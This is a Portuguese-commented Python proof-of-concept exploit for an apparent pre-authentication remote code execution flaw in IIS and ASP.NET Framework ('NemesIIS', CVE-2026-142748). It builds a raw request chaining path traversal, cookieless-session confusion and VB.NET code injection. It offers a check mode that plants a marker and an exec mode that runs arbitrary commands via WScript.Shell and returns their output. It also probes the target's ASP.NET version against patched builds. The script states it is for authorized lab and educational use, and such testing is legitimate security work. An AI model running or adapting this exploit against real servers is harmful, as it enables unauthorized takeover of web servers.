#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS / CVE-2026-142748 - laboratorio e PoC
==============================================

USO APENAS EM SISTEMAS QUE VOCE POSSUI OU TEM AUTORIZACAO ESCRITA.
Este script foi feito para um lab isolado (Kali -> Windows/IIS) e para
conteudo educacional.

O que ele faz
-------------
Envia UMA requisicao GET crua (socket, sem normalizacao do cliente HTTP) que
encadeia tres falhas do IIS + ASP.NET Framework:

  Gadget A - traversal com "..." no caminho legado (targetFramework < 4.6.2)
  Gadget B - confusao path/query no filtro de sessao cookieless "/(X(A))/"
  Gadget C - injecao de VB.NET no #ExternalSource("arquivo") do compilador

O codigo injetado roda em Shared Sub New (.cctor) antes da excecao de PathInfo.
No modo check ele grava "NEMESIIS-RCE:<hostname>" e o header X-NemesIIS.
No modo exec ele executa um comando via WScript.Shell e devolve o stdout.

Exemplos
--------
  # so verifica (nao executa comando)
  python3 nemesiis.py --target http://192.168.56.20 --check

  # executa whoami (comando vai no header X-Cmd, sem limite de tamanho)
  python3 nemesiis.py --target http://192.168.56.20 --cmd "whoami"

  # comando com barras/espacos
  python3 nemesiis.py --target http://192.168.56.20 \
      --cmd "cmd /c dir C:\\inetpub\\wwwroot"

  # carrier padrao do lab: C:\\poc\\carrier.aspx (criado pelo setup_windows.ps1)
  python3 nemesiis.py --target http://192.168.56.20 --check

  # variante do writeup: default.aspx stock do WinSxS (em builds onde ele compila)
  python3 nemesiis.py --target http://192.168.56.20 --check --stock

  # mostrar a requisicao sem enviar (para colar no Burp Repeater)
  python3 nemesiis.py --target http://192.168.56.20 --check --dry-run

Creditos: pesquisa original de Adam Kues / Searchlight Cyber; PoCs publicos
de dinosn (MIT) e stevenyu113228, adaptados e unificados aqui. Kit, banner e
demo por eduxcode (github.com/eduxcode).
"""

import argparse
import os
import random
import re
import socket
import ssl
import string
import sys
import time
import uuid
from urllib.parse import urlsplit

# ---------------------------------------------------------------------------
# Constantes da injecao VB.NET
# ---------------------------------------------------------------------------
LS = chr(0x2028)  # LINE SEPARATOR -> quebra de linha no codigo VB gerado
LQ = chr(0x201C)  # aspas curvas: abrem/fecham string VB e sao validas em nome de arquivo
RQ = chr(0x201D)  # fecha o #ExternalSource("...") e permite sair da string

HEADER_MARK = "X-NemesIIS"
HEADER_CMD = "X-Cmd"

# Carrier .aspx que o lab cria em C:\poc\carrier.aspx (ver setup_windows.ps1).
# No Windows 11 25H2 o default.aspx do WinSxS e um arquivo de texto que depende
# de master pages e recursos globais, entao ele nao compila sozinho e nao serve
# como carrier. Qualquer .aspx compilavel alcancavel pelo traversal serve: o
# que importa e que o ASP.NET monte o #ExternalSource com o caminho injetado.
DEFAULT_CARRIER = "poc/carrier.aspx"

# Geometria do lab (verificada contra o alvo Windows 11 25H2):
#   s_count = 4 * traversals + 16
# O mapa completo deu uma diagonal perfeita (trav=3 -> s=28/30, trav=4 ->
# s=32/34, ... trav=10 -> s=56/58). Para o default.aspx stock do WinSxS o
# offset muda (+24 em vez de +16), por isso --s-count permite ajustar.
S_COUNT_OFFSET = 16

# ---------------------------------------------------------------------------
# UI do terminal - mesmo estilo do nginx2root-lab
# (github.com/eduxcode/nginx2root-lab): banner com gradiente, tags [01],
# regua fina e marcadores ✓ / ! / ✗ / →.
# ---------------------------------------------------------------------------
AUTHOR = "eduxcode"
AUTHOR_URL = "https://github.com/eduxcode"

BANNER_ART = r"""
 _   _ _____ __  __ _____ ____ ___ ___ ____
| \ | | ____|  \/  | ____/ ___|_ _|_ _/ ___|
|  \| |  _| | |\/| |  _| \___ \| | | |\___ \
| |\  | |___| |  | | |___ ___) | | | | ___) |
|_| \_|_____|_|  |_|_____|____/___|___|____/
""".strip("\n")

BANNER_SUB = "CVE-2026-142748  ·  IIS + ASP.NET pre-auth RCE  ·  by eduxcode"

ENABLED = not os.environ.get("NO_COLOR") and (
    sys.stdout.isatty() or bool(os.environ.get("FORCE_COLOR"))
)
RESET = "\033[0m"


def _c(code, text):
    return "\033[%sm%s%s" % (code, text, RESET) if ENABLED else text


def bold(t):    return _c("1", t)
def dim(t):     return _c("2", t)
def red(t):     return _c("38;5;203", t)
def green(t):   return _c("38;5;114", t)
def yellow(t):  return _c("38;5;221", t)
def blue(t):    return _c("38;5;75", t)
def magenta(t): return _c("38;5;213", t)
def cyan(t):    return _c("38;5;80", t)
def grey(t):    return _c("38;5;245", t)


def _rgb(r, g, b, text):
    return "\033[38;2;%d;%d;%dm%s%s" % (r, g, b, text, RESET)


def _gradient(text, row, rows):
    # vermelho (topo) -> ambar (base), igual ao banner do nginx2root-lab
    t = row / max(rows - 1, 1)
    return _rgb(255, int(40 + t * 165), int(60 + (1 - t) * 20), text)


def print_banner():
    lines = BANNER_ART.splitlines()
    width = max(max(len(line) for line in lines), len(BANNER_SUB))
    print()
    for i, line in enumerate(lines):
        pad = line.center(width)
        print(_gradient(pad, i, len(lines)) if ENABLED else pad)
    rule = "─" * width
    sub = BANNER_SUB.center(width)
    print(grey(rule))
    print(_c("38;5;249", sub) if ENABLED else sub)
    print(grey(rule))
    print()


def stage(number, title, detail=""):
    print()
    print("%s %s %s" % (bold(magenta("[%02d]" % number)),
                        bold(title.ljust(12)), detail))
    print(grey("     " + "─" * min(len(detail) + 18, 72)))


def ok(text):    print("     %s %s" % (green("✓"), text))
def warn(text):  print("     %s %s" % (yellow("!"), text))
def bad(text):   print("     %s %s" % (red("✗"), text))
def arrow(text): print("     %s %s" % (blue("→"), text))
def note(text):  print("       %s" % grey(text))

# Copias do ASP.NET Web Administration Tool default.aspx dentro do WinSxS.
# Em builds antigas o arquivo e DCS-compressed e compila como VB.NET; no
# Windows 11 25H2 ele e texto e depende de master/resources, por isso o lab
# usa o carrier proprio em C:\poc\carrier.aspx. A lista fica para --stock.
WINSXS_DIRS = (
    # x86 - Windows Server 2019/2016 e Windows Server 2022 (testados em VMs)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",  # 2022, 4.8
    # Windows Server 2025 / Windows 11 LTSC 2024 in-box 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11 in-box 4.8.1 (nome do meio da Microsoft)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Instaladores offline 4.6.2 - 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    # amd64 - mesmas builds
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  # Windows 11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    # ARM64 - Windows 11 ARM64 e instalador 4.8.1
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)

# Versoes de System.Web.dll que ja contem a correcao de 2026-12-08.
FIXED_BUILDS = {
    "4.8.1": (4, 8, 9366, 0),
    "4.8": (4, 8, 4813, 0),
    "4.7": (4, 7, 4152, 0),
}


def enc(s):
    """URL-encode somente o necessario, mantendo o segmento curto."""
    out = []
    for ch in s:
        if ch == LQ:
            out.append("%E2%80%9C")
        elif ch == RQ:
            out.append("%E2%80%9D")
        elif ch == LS:
            out.append("%E2%80%A8")
        elif ch == " ":
            out.append("%20")
        elif ch == "#":
            out.append("%23")
        elif ord(ch) < 128:
            out.append(ch)
        else:
            out.append("%%%02X" % ord(ch))
    return "".join(out)


def marker_body(nonce):
    """Corpo VB que apenas prova execucao: body + header, sem rodar comando."""
    return (
        ":" + RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + "NEMESIIS-R" + RQ + ")",
        "r.Write(" + LQ + "CE:" + RQ + ")",
        "r.Write(System.Environment.MachineName)",
        "r.Headers(" + LQ + HEADER_MARK + RQ + ")=" + LQ + nonce + RQ,
        "r.Flush",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    )


def exec_body(nonce, cmd=None):
    """Corpo VB que executa cmd (via X-Cmd por padrao) e devolve stdout."""
    if cmd is None:
        source = "HttpContext.Current.Request.Headers(" + LQ + HEADER_CMD + RQ + ")"
    else:
        source = LQ + cmd + RQ
    tag = "NMS" + nonce[:4] + ":"
    return (
        ":" + RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        # NAO use "&o": em VB "&O" e o prefixo de literal octal e o compilador
        # responde "BC30035: Syntax error". "&w" nao colide com &H/&O/&B.
        "Dim w=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + source + ")",
        "r.Write(" + LQ + tag + RQ + "&w.StdOut.ReadAll())",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    )


def build_path(carrier, body, uniq, s_count=None, backtracks=14, traversals=4):
    """Monta o path completo com os tres gadgets.

    O segmento injetado precisa ficar <= 255 caracteres DEPOIS de decodificado
    (UrlSegmentMaxLength do HTTP.sys). O padding uniq e de tamanho fixo e
    aleatorio: Shared Sub New (.cctor) roda uma vez por unidade de compilacao,
    entao cada request precisa de um virtual path novo.

    carrier: caminho do .aspx relativo a raiz do drive, com "/" (ex.:
    "poc/carrier.aspx" ou "Windows/WinSxS/<dir>/default.aspx").

    traversals: quantos "/..." antes do carrier. Do webroot
    (C:\\inetpub\\wwwroot) ate a raiz do drive sao 2; a partir dai os "..." sao
    grampeados na raiz pelo path handling legado.

    s_count: padding do ultimo segmento. Se None, usa a formula do lab
    (4 * traversals + 16). O valor certo desloca o path para dentro da janela
    que dispara o branch legado sem estourar o limite de URL.
    """
    if s_count is None:
        s_count = 4 * traversals + S_COUNT_OFFSET
    vb = LS.join(body)
    return (
        "/(X(A))/" + uniq + enc(vb)
        + "/..." * traversals
        + "/" + carrier.strip("/")
        + "/" + "s" * s_count
        # Gadget B: sao DUAS barras invertidas antes de cada ".." na query.
        # Com uma barra o ASP.NET reduz o path e responde "leading .." (500).
        + "/..?" + "\\\\.." * backtracks + "?x"
    )


def parse_target(target):
    parts = urlsplit(target if "://" in target else "http://" + target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("[-] alvo invalido: use http://IP ou https://host")
    tls = parts.scheme == "https"
    port = parts.port or (443 if tls else 80)
    return parts.scheme, parts.hostname, port, tls


def send(host, port, tls, request, timeout, insecure=False):
    r"""Envia a requisicao por socket cru para preservar \, .. e %-encoding."""
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl.create_default_context()
            if insecure:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        sock.close()


def build_request(host_header, path, extra_headers=()):
    lines = [
        "GET " + path + " HTTP/1.1",
        "Host: " + host_header,
        "User-Agent: Mozilla/5.0 (NemesIIS lab)",
        "Accept: */*",
        "Connection: close",
    ]
    lines.extend(extra_headers)
    return ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def split_response(raw):
    head, _, body = raw.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    return head, status, body


def explain_400(body):
    if b"Invalid URL" in body:
        return "http.sys recusou a URL (URL invalida)"
    if len(body) <= 16 and b"Bad Request" in body:
        return "IIS respondeu 400 seco: build CORRIGIDA (patch de 2026-12-08)"
    if b"maxUrlLength" in body:
        return "ASP.NET recusou pelo tamanho antes de compilar (maxUrlLength)"
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET recusou caractere invalido no path"
    if b"Runtime Error" in body:
        return "um modulo da aplicacao falhou nessa URL"
    low = body.lower()
    if b"nginx" in low or b"tengine" in low:
        return "um proxy/WAF na frente do IIS recusou"
    if not body:
        return "corpo vazio: front-end/WAF recusou antes do IIS"
    return None


def probe_build(host, port, tls, timeout, insecure):
    """Le a versao do ASP.NET num erro detalhado de pagina inexistente."""
    try:
        raw = send(host, port, tls, build_request(
            "%s:%d" % (host, port) if port not in (80, 443) else host,
            "/a%22b.aspx"), timeout, insecure)
    except OSError as exc:
        warn("probe de build falhou: %s" % exc)
        return None
    found = re.search(rb"ASP\.NET Version:\s*([\d.]+)", raw)
    return found.group(1).decode("ascii") if found else None


def describe_build(version):
    try:
        parts = tuple(int(p) for p in version.split("."))
    except ValueError:
        return "build nao classificada: %s" % version
    parts = (parts + (0, 0, 0, 0))[:4]
    if parts[:2] == (4, 8) and parts[2] >= 9000:
        line = "4.8.1"
    elif parts[:2] == (4, 8):
        line = "4.8"
    elif parts[:2] == (4, 7):
        line = "4.7"
    elif parts[:2] == (4, 6):
        return "linha 4.6 (afetada a partir da 4.6.2); confira os updates no servidor"
    else:
        return "build fora da faixa conhecida: %s" % version
    if parts >= FIXED_BUILDS[line]:
        return "ASP.NET %s - patch de dezembro/2026 instalado (NAO vulneravel)" % version
    return "ASP.NET %s - ANTES do patch de dezembro/2026 (vulneravel se o resto bater)" % version


def main():
    ap = argparse.ArgumentParser(
        description="NemesIIS (CVE-2026-142748) - PoC para lab autorizado",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Use somente em sistemas que voce possui ou tem autorizacao escrita.")
    ap.add_argument("--no-banner", action="store_true",
                    help="nao mostra o banner de creditos (bom para scripts)")
    ap.add_argument("--target", required=True,
                    help="IP/host do IIS: http://192.168.56.20, host:8080, https://...")
    mode = ap.add_mutually_exclusive_group()
    mode.add_argument("--check", action="store_true",
                      help="apenas prova de execucao (body NEMESIIS-RCE + header); padrao")
    mode.add_argument("--cmd", metavar="CMD",
                      help="executa CMD via WScript.Shell e mostra o stdout")
    ap.add_argument("--inline-cmd", action="store_true",
                    help="coloca o comando dentro da URL em vez do header X-Cmd "
                         "(sem '/', limite ~255 bytes)")
    ap.add_argument("--carrier", default=DEFAULT_CARRIER,
                    help="caminho do .aspx carrier relativo a raiz do drive "
                         "(padrao: %s)" % DEFAULT_CARRIER)
    ap.add_argument("--winsxs", action="append",
                    help="atalho para usar Windows/WinSxS/<dir>/default.aspx como "
                         "carrier (repetivel)")
    ap.add_argument("--stock", action="store_true",
                    help="tenta a lista embutida de default.aspx do WinSxS")
    ap.add_argument("--arch", choices=["x86", "amd64", "arm64", "all"], default="all",
                    help="filtra a lista de --stock (padrao: all)")
    ap.add_argument("--s-count", type=int, default=None,
                    help="padding do ultimo segmento (padrao: 4*traversals+16)")
    ap.add_argument("--backtracks", type=int, default=14, help=argparse.SUPPRESS)
    ap.add_argument("--traversals", type=int, default=4, help=argparse.SUPPRESS)
    ap.add_argument("--timeout", type=float, default=20.0)
    ap.add_argument("--insecure", action="store_true", help="nao validar TLS")
    ap.add_argument("--dry-run", action="store_true",
                    help="imprime a requisicao crua e nao envia")
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()

    if not args.no_banner:
        print_banner()

    scheme, host, port, tls = parse_target(args.target)
    host_header = host if port == (443 if tls else 80) else "%s:%d" % (host, port)
    exec_mode = args.cmd is not None
    if exec_mode and not args.inline_cmd:
        extra_headers = [HEADER_CMD + ": " + args.cmd]
    else:
        extra_headers = []

    if args.winsxs:
        carriers = ["Windows/WinSxS/%s/default.aspx" % w for w in args.winsxs]
    elif args.stock:
        carriers = ["Windows/WinSxS/%s/default.aspx" % w
                    for w in WINSXS_DIRS
                    if args.arch == "all" or w.startswith(args.arch + "_")]
        if not carriers:
            raise SystemExit("[-] nenhum candidato WinSxS para arch=%s" % args.arch)
    else:
        carriers = [args.carrier]

    s_count = args.s_count if args.s_count is not None \
        else 4 * args.traversals + S_COUNT_OFFSET

    stage(1, "SETUP", "%s://%s:%d" % (scheme, host, port))
    arrow("modo       " + ("exec: " + args.cmd if exec_mode else "check"))
    if len(carriers) == 1:
        arrow("carrier    " + carriers[0])
    else:
        arrow("carrier    %d candidato(s) WinSxS" % len(carriers))
    arrow("geometria  trav=%d s=%d backtracks=%d" %
          (args.traversals, s_count, args.backtracks))

    nonce = uuid.uuid4().hex[:8]
    started = time.monotonic()
    rejects = forbidden = 0

    stage(2, "SEND", "%d requisicao(oes) · nonce %s" % (len(carriers), nonce))

    for idx, carrier in enumerate(carriers, 1):
        uniq = "".join(random.choices(string.ascii_letters, k=6))
        body = exec_body(nonce, None if not args.inline_cmd else args.cmd) if exec_mode \
            else marker_body(nonce)
        path = build_path(carrier, body, uniq, s_count, args.backtracks,
                          args.traversals)
        raw = build_request(host_header, path, extra_headers)

        seg = path.split("/")[2]
        decoded = __import__("urllib.parse").parse.unquote(seg)
        label = carrier.split("/")[-2] if carrier.startswith("Windows/WinSxS/") \
            else carrier
        arrow("[%d/%d] %s  %s" %
              (idx, len(carriers), cyan(label),
               grey("seg %d/%d bytes" % (len(decoded), 255))))
        if len(decoded) > 255:
            warn("segmento decodificado > 255; reduza o comando ou use --inline-cmd")
        if args.dry_run:
            note("requisicao crua (para colar no Burp Repeater):")
            print()
            print(raw.decode("latin-1"))
            return

        try:
            resp = send(host, port, tls, raw, args.timeout, args.insecure)
        except OSError as exc:
            bad("erro de rede: %s" % exc)
            continue

        head, status, rbody = split_response(resp)
        if args.verbose:
            note(status)
            note(repr(rbody[:300]))

        if exec_mode:
            tag = ("NMS" + nonce[:4] + ":").encode()
            if b"200" in status.encode() and tag in rbody:
                out = rbody.split(tag, 1)[1]
                stage(3, "RESULT", status)
                ok(bold(green("RCE confirmado")) + "  comando executado no alvo")
                if len(carriers) > 1:
                    arrow("carrier    " + carrier)
                rule = grey("     " + "─" * 60)
                print(rule)
                sys.stdout.write(out.decode("utf-8", "replace").rstrip("\n") + "\n")
                print(rule)
                return
        else:
            m = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", rbody)
            h = re.search(rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode() + rb"[ \t]*\r?$", head)
            if m or h:
                stage(3, "RESULT", status)
                ok(bold(green("VULNERAVEL")) + "  execucao pre-auth confirmada")
                if m:
                    arrow("body    NEMESIIS-RCE:" + yellow(m.group(1).decode("latin-1")))
                if h:
                    arrow("header  X-NemesIIS:" + yellow(nonce))
                if len(carriers) > 1:
                    arrow("carrier " + carrier)
                return

        if " 400 " in status:
            warn(status)
            why = explain_400(rbody)
            if why:
                note("→ " + why)
            rejects += 1
        else:
            note(status)
            rejects = 0
        forbidden = forbidden + 1 if " 403 " in status else 0
        if rejects >= 2:
            warn("dois 400 seguidos: o build corrigido rejeita a URL; parando")
            break
        if forbidden >= 3:
            warn("tres 403 seguidos: filtro/politica bloqueia o formato; parando")
            break

    if args.dry_run:
        return

    stage(3, "RESULT", "nenhum candidato confirmou")
    bad("nao confirmado em %d candidato(s) %s" %
        (idx, grey("(%.1fs)" % (time.monotonic() - started))))
    version = probe_build(host, port, tls, args.timeout, args.insecure)
    if version:
        arrow(describe_build(version))
    else:
        warn("sem versao de ASP.NET no erro; confira no Windows:")
        note("(Get-Item C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\System.Web.dll).FileVersion")
    arrow("confira se o carrier existe e se o app compila .aspx:")
    note("Test-Path C:\\poc\\carrier.aspx")
    note("iisreset")
    arrow("se estiver usando o default.aspx stock do WinSxS, ajuste a geometria:")
    note("--stock --s-count 40   (trav=4; no 25H2 o arquivo stock nao compila)")
    sys.exit(1)


if __name__ == "__main__":
    main()
